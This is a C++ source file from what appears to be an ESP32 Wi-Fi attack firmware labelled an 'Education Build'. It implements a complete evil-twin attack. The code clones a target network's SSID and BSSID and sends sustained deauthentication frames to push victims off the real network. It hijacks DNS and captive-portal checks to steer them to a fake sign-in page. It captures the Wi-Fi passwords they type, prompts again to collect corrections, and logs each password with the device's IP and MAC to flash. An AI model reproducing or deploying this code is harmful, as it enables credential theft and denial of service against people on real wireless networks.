/* ESP32 Deauther (Education Build) - evil twin */

#include "EvilTwin.h"

#include "Attack.h"
#include "CLI.h"
#include "Scanner.h"
#include "Targets.h"
#include "WebUI.h"
#include "raw80211.h"
#include "portal_page.h"
#include "webui_page.h"
#include "utils.h"

#include <WiFi.h>
#include <WebServer.h>
#include <DNSServer.h>
#include <LittleFS.h>
#include <esp_wifi.h>
#include <esp_netif.h>

// esp_efuse_mac_get_default moved headers between Arduino core 2.x and 3.x.
#if __has_include(<esp_mac.h>)
  #include <esp_mac.h>
#else
  #include <esp_system.h>
#endif

/*
   Mapping a portal client's IP back to its MAC needs the AP's DHCP lease
   table, and that API was replaced wholesale between IDF majors:

     Arduino core 2.x / IDF 4.x  esp_netif_get_sta_list()          <esp_netif_sta_list.h>
     Arduino core 3.x / IDF 5.x  esp_wifi_ap_get_sta_list_with_ip()<esp_wifi_ap_get_sta_list.h>

   The two headers do not coexist in any release, so testing for them is a
   reliable way to tell the versions apart. Both fill the same
   {uint8_t mac[6]; esp_ip4_addr_t ip;} pair, so only the call differs.
 */
#if __has_include(<esp_wifi_ap_get_sta_list.h>)
  #include <esp_wifi_ap_get_sta_list.h>
  #define STA_IP_LIST_IDF5 1
#elif __has_include(<esp_netif_sta_list.h>)
  #include <esp_netif_sta_list.h>
  #define STA_IP_LIST_IDF4 1
#endif

EvilTwin evilTwin;

namespace {
    WebServer portalServer(80);
    DNSServer portalDNS;

    const IPAddress PORTAL_IP(192, 168, 4, 1);
    const IPAddress PORTAL_MASK(255, 255, 255, 0);

    /*
       Setting the softAP MAC is only accepted by the driver in some states.
       Try the cheap path first; if the driver refuses, bounce the radio and
       try again, then put promiscuous mode back the way the scanner needs it.
     */
    bool setApMac(const uint8_t* mac) {
        if (esp_wifi_set_mac(WIFI_IF_AP, mac) == ESP_OK) return true;

        esp_wifi_stop();
        esp_err_t err = esp_wifi_set_mac(WIFI_IF_AP, mac);
        esp_wifi_start();

        // esp_wifi_stop() dropped our promiscuous config; restore it.
        esp_wifi_set_promiscuous(true);
        scanner.begin();

        return err == ESP_OK;
    }
}

void EvilTwin::begin() {
    cred_count = 0;
}

// ===================== START / STOP ===================== //

bool EvilTwin::start(int apIndex, bool withDeauth, const char* key) {
    AccessPoint* a = targets.ap(apIndex);

    if (!a) {
        Serial.println(F("[twin] no such AP - run 'scan aps' and check 'aps'"));
        return false;
    }

    if (strlen(a->ssid) == 0) {
        Serial.println(F("[twin] that AP has no visible SSID, cannot clone it"));
        return false;
    }

    // Copy out of the list first: startManual() clears the target fields,
    // and passing it a pointer into our own member would alias the strncpy.
    uint8_t bssid[6];
    char    ssid[33];
    uint8_t channel = a->channel;

    memcpy(bssid, a->bssid, 6);
    strncpy(ssid, a->ssid, 32);
    ssid[32] = 0;

    Serial.printf("[twin] cloning \"%s\" (%s) on channel %u\r\n",
                  ssid, macToStr(bssid).c_str(), channel);

    /*
       BSSID cloning and sustained deauth are mutually exclusive.

       A deauth frame is addressed FROM a BSSID. If the twin wears the
       target's BSSID, every deauth we send also tells our own clients to
       leave - we would be evicting the victims we just caught.

       So: with --deauth we keep our own MAC. The victim then sees two APs
       advertising the same SSID; we can hammer the real one indefinitely
       while ours stays up, which is what actually holds them on the twin.
       Without --deauth there is nothing to conflict with, so we clone the
       BSSID for the most complete impersonation possible.
     */
#if EVILTWIN_CLONE_BSSID
    if (withDeauth) {
        bssid_cloned = false;
        Serial.println(F("[twin] BSSID clone: off (paired deauth needs a distinct BSSID)"));
    } else {
        bssid_cloned = setApMac(bssid);
        Serial.printf("[twin] BSSID clone: %s\r\n",
                      bssid_cloned ? "yes" : "refused by driver, using own MAC");
    }
#else
    bssid_cloned = false;
#endif

    if (!startManual(ssid, channel, withDeauth, key)) return false;

    // Only now, so the paired deauth knows which AP it is displacing.
    memcpy(target_bssid, bssid, 6);
    return true;
}

bool EvilTwin::startManual(const char* ssid, uint8_t channel, bool withDeauth, const char* key) {
    if (running) stop();

    // The scanner hops channels and the portal must not move, so stop it.
    scanner.stop();
    attack.stopBeacon();
    attack.stopProbe();

    // Only one HTTP server can own port 80.
    webUI.stop();

    strncpy(target_ssid, ssid, 32);
    target_ssid[32] = 0;
    target_channel  = channel;
    deauth_paired   = withDeauth;

    /*
       WPA2 has a hard 8-character minimum in IEEE 802.11i. The driver
       silently drops a shorter passphrase and brings the AP up OPEN, which
       would look like the feature failing - so reject it loudly instead.
     */
    target_key[0] = 0;

    if (key && key[0]) {
        if (strlen(key) < WPA2_MIN_KEY_LEN) {
            Serial.printf("[twin] passphrase too short (%u chars). WPA2 requires at least %d.\r\n",
                          (unsigned)strlen(key), WPA2_MIN_KEY_LEN);
            Serial.println(F("[twin] aborted - use a longer key, or omit it for an open twin"));
            webUI.start();
            return false;
        }
        strncpy(target_key, key, 64);
        target_key[64] = 0;
    }

    // Cleared here; start() fills it back in once the AP is up. A manual
    // twin has no known BSSID, so its paired deauth has nothing to aim at
    // and update() will skip it.
    memset(target_bssid, 0, 6);

    WiFi.softAPConfig(PORTAL_IP, PORTAL_IP, PORTAL_MASK);

    /*
       Two very different attacks share this call.

       OPEN twin (no key): the victim must be talked into typing the
       password on the portal. The missing padlock is the tell.

       WPA2 twin (real key supplied): the 4-way handshake succeeds because
       we hold the same shared secret, so the victim's device auto-joins
       with no prompt and nothing on screen changes. There is no tell.
       That is the point - WPA2-PSK authenticates the NETWORK, not the
       ACCESS POINT, so anyone holding the PSK is a perfect impersonator.
     */
    if (!WiFi.softAP(target_ssid, target_key[0] ? target_key : nullptr,
                     target_channel, false, 8)) {
        Serial.println(F("[twin] failed to bring up the access point"));
        webUI.start();
        return false;
    }

    portalDNS.setErrorReplyCode(DNSReplyCode::NoError);
    portalDNS.start(53, "*", PORTAL_IP);   // every name resolves to us

    setupRoutes();
    portalServer.begin();

    raw80211::setChannel(target_channel, true);

    /* Promiscuous mode hands every frame in the air to a callback. While
       the twin is up we want that CPU serving DHCP, DNS and HTTP instead -
       it is the difference between a portal that snaps open and one that
       times out. Restored in stop(). */
    esp_wifi_set_promiscuous(false);

    running     = true;
    last_deauth = millis();

    Serial.println(F("------------------------------------------------"));
    Serial.printf("[twin] RUNNING   SSID \"%s\"  ch %u  security %s  portal http://%s/\r\n",
                  target_ssid, target_channel, securityStr().c_str(),
                  PORTAL_IP.toString().c_str());
    if (target_key[0]) {
        Serial.printf("[twin] WPA2 key \"%s\" - clients join SILENTLY, no portal needed\r\n", target_key);
    }
    Serial.printf("[twin] paired deauth: %s\r\n", deauth_paired ? "ON" : "off");
    Serial.println(F("[twin] 'twin creds' to list captures, 'twin stop' to end"));
    Serial.println(F("------------------------------------------------"));

#if ATTACK_AUDIT_LOG
    {
        uint32_t s = millis() / 1000;
        Serial.printf("[audit %02u:%02u:%02u] eviltwin START target=\"%s\"\r\n",
                      s / 3600, (s / 60) % 60, s % 60, target_ssid);
    }
#endif

    return true;
}

void EvilTwin::stop() {
    if (!running) return;

    running       = false;
    deauth_paired = false;

    portalServer.stop();
    portalDNS.stop();
    WiFi.softAPdisconnect(true);

    // Give the AP interface its factory MAC back, otherwise the admin AP
    // keeps impersonating the target after the demo is over.
    if (bssid_cloned) {
        uint8_t base[6];

        esp_efuse_mac_get_default(base);
        base[5] += 1; // the offset the ESP-IDF uses for the softAP interface
        setApMac(base);
        bssid_cloned = false;
    }

    // Put the sniffer back the way the scanner expects to find it.
    esp_wifi_set_promiscuous(true);
    scanner.begin();

    Serial.printf("[twin] stopped, %d credential(s) captured\r\n", cred_count);

#if ATTACK_AUDIT_LOG
    {
        uint32_t s = millis() / 1000;
        Serial.printf("[audit %02u:%02u:%02u] eviltwin STOP\r\n", s / 3600, (s / 60) % 60, s % 60);
    }
#endif

    webUI.start();
}

// ===================== RUN LOOP ===================== //

void EvilTwin::update() {
    if (!running) return;

    /* A phone's captive-portal check fires a burst of DNS lookups and then
       gives up fast. One lookup per loop is not enough to keep up, and a
       missed lookup is what makes the sign-in page "not load". */
    for (int i = 0; i < 8; i++) portalDNS.processNextRequest();

    portalServer.handleClient();

    /*
       Paired deauth - but ONLY until somebody actually joins the twin.

       This is the bug that made the portal unusable. With a cloned BSSID
       the rogue AP uses the target's MAC, so a broadcast deauth "from" that
       BSSID is indistinguishable from our own AP telling its clients to get
       off. The victim associates, our next burst kicks them straight back
       off, and the sign-in page never finishes loading.

       Once a client is on the twin the displacement job is done, so stop
       transmitting and let them reach the portal. If they wander back to
       the real AP the count drops to zero and the deauth resumes by itself.
     */
    /* Only hold back if we ARE wearing the target's BSSID, where our own
       deauth would evict our own clients. With a distinct BSSID (the normal
       case for --deauth) it runs continuously, which is what keeps victims
       from drifting back to the real network. */
    const bool wouldEvictOurOwn = bssid_cloned && WiFi.softAPgetStationNum() > 0;

    if (deauth_paired && !wouldEvictOurOwn && (millis() - last_deauth >= 150)) {
        last_deauth = millis();

        if (macIsValid(target_bssid)) {
            attack.sendDeauthFrame(target_bssid, BROADCAST_MAC, DEAUTH_REASON, target_channel);
        }
    }
}

// ===================== HTTP ===================== //

void EvilTwin::setupRoutes() {
    portalServer.on("/",     HTTP_GET,  [this]() { handlePortal(); });
    portalServer.on("/auth", HTTP_POST, [this]() { handleAuth(); });

    /*
       Keep the operator in control.

       Starting the twin replaces the control AP, so whoever launched it
       from the dashboard immediately loses the dashboard - which looks
       exactly like the twin failing. Serving the admin console here means
       you join the rogue AP like a victim would and still drive the device
       from /admin, watching captures land live.
     */
    portalServer.on("/admin", HTTP_GET, []() {
        portalServer.send_P(200, "text/html", WEBUI_HTML);
    });
    portalServer.on("/cmd", HTTP_GET, []() {
        portalServer.send(200, "text/plain", cli.exec(portalServer.arg("c")));
    });
    portalServer.on("/api/state", HTTP_GET, []() {
        portalServer.send(200, "application/json", webUI.stateJSON());
    });

    /*
       Every OS probes a well-known URL to decide whether it is behind a
       captive portal: Android /generate_204, Apple /hotspot-detect.html,
       Windows /connecttest.txt, Firefox /canonical.html.

       Answering those with a 302 to our root is far more reliable than
       serving the page inline. A redirect is unambiguous - the OS knows it
       is intercepted and opens its sign-in browser at the Location we give
       it. Serving 200 + HTML makes some Android builds decide the network
       is merely broken, and they show no sign-in prompt at all.
     */
    portalServer.onNotFound([this]() { redirectToPortal(); });
}

void EvilTwin::redirectToPortal() {
    portalServer.sendHeader("Location", String("http://") + PORTAL_IP.toString() + "/", true);
    portalServer.sendHeader("Cache-Control", "no-store");
    portalServer.send(302, "text/plain", "");
}

void EvilTwin::handlePortal() {
    String page = FPSTR(PORTAL_HTML);

    page.replace("%SSID%", sanitizeSSID(String(target_ssid)));

    // Second and later visits from a device that already submitted get the
    // "that did not work" nudge, which is how a real portal harvests a
    // correction when the first guess was a typo.
    bool retry = false;

    for (int i = 0; i < cred_count; i++) {
        if (String(creds[i].clientIP) == portalServer.client().remoteIP().toString()) {
            retry = true;
            break;
        }
    }

    page.replace("%ERROR%", retry
                 ? "<div class=\"err\">That password was not accepted. Please try again.</div>"
                 : "");

    portalServer.sendHeader("Cache-Control", "no-store");
    portalServer.send(200, "text/html", page);
}

void EvilTwin::handleAuth() {
    String password = portalServer.arg("password");
    String ip       = portalServer.client().remoteIP().toString();

    if (password.length() > 0) {
        addCredential(password.c_str(), ip);
    }

    String page = FPSTR(PORTAL_DONE_HTML);

    portalServer.sendHeader("Cache-Control", "no-store");
    portalServer.send(200, "text/html", page);
}

// ===================== CAPTURE ===================== //

bool EvilTwin::lookupClientMac(const String& ip, uint8_t* macOut) {
    wifi_sta_list_t wifiList;

    memset(macOut, 0, 6);

    if (esp_wifi_ap_get_sta_list(&wifiList) != ESP_OK) return false;

#if defined(STA_IP_LIST_IDF5)
    wifi_sta_mac_ip_list_t ipList;

    if (esp_wifi_ap_get_sta_list_with_ip(&wifiList, &ipList) != ESP_OK) return false;

    for (int i = 0; i < ipList.num; i++) {
        if (IPAddress(ipList.sta[i].ip.addr).toString() == ip) {
            memcpy(macOut, ipList.sta[i].mac, 6);
            return true;
        }
    }
#elif defined(STA_IP_LIST_IDF4)
    esp_netif_sta_list_t netifList;

    if (esp_netif_get_sta_list(&wifiList, &netifList) != ESP_OK) return false;

    for (int i = 0; i < netifList.num; i++) {
        if (IPAddress(netifList.sta[i].ip.addr).toString() == ip) {
            memcpy(macOut, netifList.sta[i].mac, 6);
            return true;
        }
    }
#else
    /* Some future core with neither API. One connected client means there
       is no ambiguity about who submitted the form; more than one and we
       record the IP only. The password is the point either way. */
    if (wifiList.num == 1) {
        memcpy(macOut, wifiList.sta[0].mac, 6);
        return true;
    }
#endif

    return false;
}

void EvilTwin::addCredential(const char* password, const String& ip) {
    Credential c;

    strncpy(c.ssid, target_ssid, 32);
    c.ssid[32] = 0;
    strncpy(c.password, password, 64);
    c.password[64] = 0;
    strncpy(c.clientIP, ip.c_str(), 15);
    c.clientIP[15] = 0;
    c.uptime = millis();
    lookupClientMac(ip, c.clientMac);

    if (cred_count < MAX_CREDS) {
        creds[cred_count++] = c;
    } else {
        // Ring behaviour: keep the newest, drop the oldest.
        for (int i = 0; i < MAX_CREDS - 1; i++) creds[i] = creds[i + 1];
        creds[MAX_CREDS - 1] = c;
    }

    Serial.println(F("================================================"));
    Serial.println(F("  CREDENTIAL CAPTURED"));
    Serial.printf("  network : %s\r\n", c.ssid);
    Serial.printf("  password: %s\r\n", c.password);
    Serial.printf("  from    : %s", c.clientIP);
    if (macIsValid(c.clientMac)) Serial.printf("  (%s)", macToStr(c.clientMac).c_str());
    Serial.println();
    Serial.println(F("================================================"));

    logToFlash(c);
}

void EvilTwin::logToFlash(const Credential& c) {
    File f = LittleFS.open(PORTAL_LOG_FILE, FILE_APPEND);

    if (!f) return;

    f.printf("%lu,%s,%s,%s,%s\n",
             (unsigned long)c.uptime,
             c.ssid,
             c.password,
             c.clientIP,
             macIsValid(c.clientMac) ? macToStr(c.clientMac).c_str() : "");
    f.close();
}

Credential* EvilTwin::cred(int i) {
    if (i < 0 || i >= cred_count) return nullptr;
    return &creds[i];
}

void EvilTwin::clearCreds() {
    cred_count = 0;
    LittleFS.remove(PORTAL_LOG_FILE);
    Serial.println(F("[twin] captured credentials cleared"));
}

int EvilTwin::clientCount() const {
    return running ? WiFi.softAPgetStationNum() : 0;
}

void EvilTwin::printCreds() const {
    if (cred_count == 0) {
        Serial.println(F("no credentials captured"));
        return;
    }

    Serial.println(F("  #  network                          password                         from"));
    Serial.println(F("  -  -------------------------------  -------------------------------  ---------------"));

    for (int i = 0; i < cred_count; i++) {
        Serial.printf("  %-2d %-31s  %-31s  %s\r\n",
                      i, creds[i].ssid, creds[i].password, creds[i].clientIP);
    }
}

String EvilTwin::credsJSON() const {
    String json = "[";

    for (int i = 0; i < cred_count; i++) {
        if (i > 0) json += ",";
        json += "{\"ssid\":\"" + jsonEscape(String(creds[i].ssid)) + "\",";
        json += "\"password\":\"" + jsonEscape(String(creds[i].password)) + "\",";
        json += "\"ip\":\"" + String(creds[i].clientIP) + "\",";
        json += "\"mac\":\"" + macToStr(creds[i].clientMac) + "\",";
        json += "\"uptime\":" + String(creds[i].uptime) + "}";
    }
    json += "]";
    return json;
}
